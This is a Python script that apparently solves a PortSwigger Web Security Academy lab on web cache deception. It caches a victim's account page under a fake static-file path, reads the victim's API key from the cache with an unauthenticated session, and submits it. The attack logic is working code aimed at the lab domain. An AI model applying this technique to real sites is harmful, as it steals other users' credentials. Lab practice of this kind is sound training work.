from html.parser import HTMLParser
import re
import sys
import time
import requests
from rich.console import Console
from rich.markup import escape
from rich.panel import Panel
from rich.rule import Rule

from LAB_selenium import main as start_selenium

console = Console()
session = requests.Session()
TEST = False        ## da impostare a true se si vuole vedere il test della discrepanza path mapping

class CsrfTokenParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.token = None

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "input":
            attributes = dict(attrs)
            if attributes.get("name") == "csrf":
                self.token = attributes.get("value")

def get_csrf_token(html):
    parser = CsrfTokenParser()
    parser.feed(html)
    return parser.token

class DivTextParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.div_stack = []
        self.found = False
        self.matching_divs = []

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "div":
            self.div_stack.append([])

    def handle_data(self, data):
        for content in self.div_stack:
            content.append(data)

    def handle_endtag(self, tag):
        if tag.lower() == "div" and self.div_stack:
            content = "".join(self.div_stack.pop())
            if "your api key" in content.casefold():
                self.found = True
                self.matching_divs.append(content)

def has_api_key_div(html):
    parser = DivTextParser()
    parser.feed(html)
    return parser.found or any(
        "your api key" in "".join(content).casefold()
        for content in parser.div_stack
    )

def get_api_key_values(html):
    parser = DivTextParser()
    parser.feed(html)
    div_contents = parser.matching_divs + [
        "".join(content)
        for content in parser.div_stack
        if "your api key" in "".join(content).casefold()
    ]
    values = []
    for content in div_contents:
        match = re.search(
            r"your\s+api\s+key\s+is\s*:\s*(.+)",
            content,
            flags=re.IGNORECASE,
        )
        if match:
            value = match.group(1).strip()
            if value and value not in values:
                values.append(value)
    return values

def print_step(title, detail):
    console.print()
    console.print(Rule(title, style="cyan"))
    console.print(detail)

def print_status(label, response):
    style = "green" if response.status_code < 400 else "red"
    console.print(f"  {label:<22} [bold {style}]HTTP {response.status_code}[/]")
    for header in ("X-Cache", "Cache-Control"):
        value = response.headers.get(header)
        display_value = escape(value) if value is not None else "[dim]not present[/]"
        console.print(f"  {header:<22} {display_value}")

def print_response_diff(first, second):
    print_step("RESPONSE COMPARISON", "First response versus retry")
    if first.status_code != second.status_code:
        console.print(f"  Status: {first.status_code} -> {second.status_code}")

    first_headers = {name.lower(): (name, value) for name, value in first.headers.items()}
    second_headers = {name.lower(): (name, value) for name, value in second.headers.items()}
    sensitive_headers = {
        "set-cookie",
        "authorization",
        "proxy-authorization",
        "www-authenticate",
    }
    for name in sorted(first_headers.keys() | second_headers.keys()):
        old_name, old_value = first_headers.get(name, (name, None))
        new_name, new_value = second_headers.get(name, (name, None))
        if old_value == new_value:
            continue
        label = new_name or old_name
        if name in sensitive_headers:
            old_value = "[redacted]" if old_value is not None else "[absent]"
            new_value = "[redacted]" if new_value is not None else "[absent]"
        else:
            old_value = escape(old_value) if old_value is not None else "[absent]"
            new_value = escape(new_value) if new_value is not None else "[absent]"
        console.print(f"  {label}: {old_value} -> {new_value}")

    if first.content != second.content:
        console.print(
            f"  Body: changed ({len(first.content)} -> {len(second.content)} bytes)"
        )
    else:
        console.print("  Body: unchanged")

def get_with_cache_retry(
    session: requests.Session,
    url: str,
    label: str,
    allow_redirects: bool = False,
    retry_on_miss: bool = True,
    show_api_key: bool = False,
):
    response = session.get(
        url,
        timeout=15,
        allow_redirects=allow_redirects,
    )
    print_status(label, response)
    if show_api_key:
        print_api_key_div(f"{label} first response", response)

    if retry_on_miss and response.headers.get("X-Cache", "").strip().casefold() == "miss":
        print_step("CACHE RETRY - to check if becomes a hit", f"X-Cache is present and is miss; repeating GET {url}")
        retry = session.get(
            url,
            timeout=15,
            allow_redirects=allow_redirects,
        )
        print_status(f"{label} retry", retry)
        if show_api_key:
            print_api_key_div(f"{label} retry response", retry)
        print_response_diff(response, retry)
        return retry

    if show_api_key:
        print_api_key_div(label, response)
    return response

def get_max_age(response):
    for directive in response.headers.get("Cache-Control", "").split(","):
        name, separator, value = directive.strip().partition("=")
        if name.casefold() == "max-age" and separator:
            value = value.strip().strip('"')
            if value.isdigit():
                return int(value)
    return None

global_api_keys=[]
def print_api_key_div(label, response):
    api_keys = get_api_key_values(response.text)
    global_api_keys=api_keys
    found = has_api_key_div(response.text)
    result = "[bold green]FOUND[/]" if found else "[bold red]NOT FOUND[/]"
    console.print(f"  {label:<22} Matching API-key <div>: {result}")
    for api_key in api_keys:
        console.print(f"  {'API key':<22} [bold]{escape(api_key)}[/]")
    if found:
        time.sleep(10) 
    max_age = get_max_age(response)
    console.print(f"  {'Max Age':<22} {max_age}")

def print_cache_exposure(url, response):
    max_age = get_max_age(response)
    cache_status = response.headers.get("X-Cache", "").strip().casefold()
    if (
        not has_api_key_div(response.text)
        or not cache_status.startswith("hit")
        or max_age is None
        or max_age <= 0
    ):
        return

    console.print(
        Panel.fit(
            "[bold red]API key found in a cached response[/]\n"
            f"[bold]URL:[/] {escape(url)}\n"
            f"[bold]Cache lifetime:[/] up to {max_age} seconds\n"
            "Another request to this URL through the same shared cache may "
            "receive the same response, including the API key.",
            title="Potential cache exposure",
            border_style="red",
        )
    )

def check_fresh_client(url, expected_api_key):
    print_step("FRESH CLIENT CHECK - WITHOUT LOGIN", f"Unauthenticated GET {url}")
    client = requests.Session()
    response = client.get(url, timeout=15, allow_redirects=False)
    print_status("Fresh client", response)

    api_keys = get_api_key_values(response.text)
    if not api_keys:
        console.print("  [yellow]API-key div not present for the fresh client.[/]")
    elif expected_api_key and expected_api_key in api_keys:
        console.print(
            "  [bold red]Same API-key value is visible without the login session.[/]"
        )
    else:
        console.print(
            "  [yellow]An API-key div is present, but its value differs from the "
            "authenticated response.[/]"
        )
    console.print(
        "  [dim]This uses a fresh cookie session but the same source IP.[/]"
    )

if len(sys.argv) != 2:
    print(f"Usage: python {sys.argv[0]} LAB_ID")
    sys.exit(1)

lab_id = sys.argv[1].strip()
base_url = f"https://{lab_id}.web-security-academy.net"

if TEST:
    print_step("INITIAL REQUEST", f"GET {base_url}/")
    response = get_with_cache_retry(
        session,
        base_url + "/",
        "Home page",
        retry_on_miss=False,
    )

    time.sleep(2)

    if response.status_code != 200:
        print_step("STOP", f"Initial request to {base_url}/ returned HTTP {response.status_code}. EXITING...")
        sys.exit(1)

    print_step("BEFORE LOGIN", f"GET {base_url}/my-account")
    response = get_with_cache_retry(
        session,
        base_url + "/my-account",
        "Account before login",
        retry_on_miss=False,
    )
    console.print(f"  {'Redirect':<22} {response.headers.get('Location', 'none')}")

    time.sleep(2)

    print_step("LOGIN PAGE", f"GET {base_url}/login")
    login_page = get_with_cache_retry(
        session,
        base_url + "/login",
        "Login page",
        allow_redirects=True,
        retry_on_miss=False,
    )

    time.sleep(2)

    if login_page.status_code >= 400:
        print_step("LOGIN ERROR", "Could not load the login form.")
        console.print(login_page.text[:1000], markup=False)
        sys.exit(1)

    csrf_token = get_csrf_token(login_page.text)
    if not csrf_token:
        print_step("LOGIN ERROR", "No CSRF token was found in the login form.")
        sys.exit(1)

    payload = {
        "username": "wiener",
        "password": "peter",
        "csrf": csrf_token,
    }

    response = session.post(
        base_url + "/login",
        data=payload,
        timeout=15,
        allow_redirects=False,
    )

    time.sleep(2)

    print_step("LOGIN", f"POST {base_url}/login")
    print_status("Login", response)
    console.print(f"  {'Redirect':<22} {response.headers.get('Location', 'none')}")

    time.sleep(2)

    if response.status_code >= 400:
        print_step("LOGIN ERROR", "Server response body (first 1000 characters):")
        console.print(response.text[:1000], markup=False)
        sys.exit(1)

    response = get_with_cache_retry(
        session,
        base_url + "/my-account",
        "GET /my-account",
        retry_on_miss=False,
    )

    time.sleep(2)

    if response.status_code != 200:
        print_step("STOP", f"Account page redirected to {response.headers.get('Location', 'unknown')}.")
        sys.exit(1)

    print_step("AUTHENTICATED ACCOUNT", f"GET {base_url}/my-account")
    print_api_key_div("GET /my-account", response)

    path_without_extension = "/my-account/abc"
    url_without_extension = base_url + path_without_extension
    print_step("ADDING NON-EXISTENT SEGMENT", f"GET {url_without_extension}")
    response = get_with_cache_retry(
        session,
        url_without_extension,
        path_without_extension,
        retry_on_miss=False,
    )
    print_api_key_div(path_without_extension, response)

    time.sleep(2)

    path_with_extension = path_without_extension + ".css"
    url_with_extension = base_url + path_with_extension
    print_step(
        "ADDING STATIC EXTENSION",
        f"URL updated:\n{url_without_extension}\n-> {url_with_extension}",
    )
    response = get_with_cache_retry(
        session,
        url_with_extension,
        path_with_extension,
        show_api_key=True,
    )

    time.sleep(2)

    api_keys = get_api_key_values(response.text)
    check_fresh_client(
        url_with_extension,
        api_keys[0] if api_keys else None,
    )

    print_cache_exposure(url_with_extension, response)

    cache_status = response.headers.get("X-Cache", "").strip()
    cache_max_age = get_max_age(response)

time.sleep(2)

############################
# TIME TO DELIVER THE EXPLOIT - AND CHECK THE ACCESS LOG
############################
for i in range(0, 120):
    # generate a new uuid for the next request to avoid hitting the cache again
    uuid = str(int(time.time() * 1000))
    caching_path = "/my-account" + "/carlito" + uuid + ".js"
    page_to_be_cached = base_url + caching_path
    print("\n\n\t\t[*] The page to be cached is: ", page_to_be_cached, "\n\n")
    if(start_selenium(1, lab_id, uuid, page_to_be_cached) == 1):
        print_step(
            "SELENIUM AUTOMATION",
            "Successfully completed the exploit delivery.",
        )

        # time_to_wait = cache_max_age - 10 + i
        time_to_wait = i
        ## trovata una key dopo circa 49 secondi totali, da verificare

        print_step(
            "WAITING FOR CACHE EXPOSURE",
            f"Waiting for {time_to_wait} seconds to let the victim cache the page {page_to_be_cached} .",
        )

        time.sleep(time_to_wait)
        print("now it's " + time.strftime("%Y-%m-%d %H:%M:%S", time.localtime()))

        new_void_session = requests.Session()
        print_step(
            "CHECKING CACHE EXPOSURE",
            f"GET {page_to_be_cached} to check if the API key is exposed in the cached response.",
        )

        response = get_with_cache_retry(
            new_void_session,
            page_to_be_cached,
            caching_path,
            show_api_key=True,
            retry_on_miss=False,
        )

        if response.status_code == 200: #and has_api_key_div(response.text):
            print_step(
                "CACHE EXPOSURE CONFIRMED",
                f"API key is exposed in the cached response for {page_to_be_cached}.",
            )
            api_keys = get_api_key_values(response.text)
            break
    else:
        print_step(
            "SELENIUM AUTOMATION",
            "Failed to complete.",
        )

    print_step("RETRYING WITHIN CACHE LIFETIME with i=" + str(i), f"GET {url_with_extension} to check if the cache is still valid.")
    time.sleep(5)

############################
# TIME TO SUBMIT THE LAB
# with selenium
############################

print_step("SUBMITTING THE LAB", f"Submitting the lab with the discovered API key {api_keys[0]} to check if the exploit was successful.")

start_selenium(1, lab_id, exploit=False, soluzione=api_keys[0] if api_keys else "")